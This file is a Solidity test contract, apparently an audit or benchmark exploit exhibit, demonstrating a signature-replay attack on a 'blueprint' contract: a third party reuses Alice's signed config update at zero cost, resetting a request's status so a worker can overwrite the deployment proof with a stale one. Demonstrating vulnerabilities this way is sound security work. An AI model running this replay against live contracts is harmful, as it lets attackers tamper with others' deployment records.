// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        address alice = vm.addr(0xA11CE);
        address bob = address(0xB0B);
        address worker = address(0xBEEF);

        // Zero-cost token regime: payment address enabled, update cost defaults to 0.
        blueprint.addPaymentAddress(address(mockToken));

        bytes32 pid = keccak256("replay-zero-cost-project");
        string memory proposal = "proposal";
        string memory server = "server";

        vm.prank(alice);
        bytes32 req = blueprint.createAgentWithToken(pid, proposal, address(0), server, address(mockToken));

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, req);

        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, req, "proof-v1");

        assertEq(_reqStatus(req), 5, "expected GeneratedProof before replay");

        string memory oldConfig = "old-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, oldConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Bob replays Alice's signature; zero update cost means no token transfer is needed.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, req, oldConfig, sig);

        assertEq(_reqStatus(req), 2, "replay did not reset status to Pickup");

        // The reset lets the worker resubmit an old proof and overwrite deploymentProof.
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, req, "old-proof");
        assertEq(blueprint.getDeploymentProof(req), "old-proof", "old proof not accepted");
    }

    function _reqStatus(bytes32 requestID) private view returns (uint256 st) {
        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "status call failed");
        (st,) = abi.decode(ret, (uint256, address));
    }
}

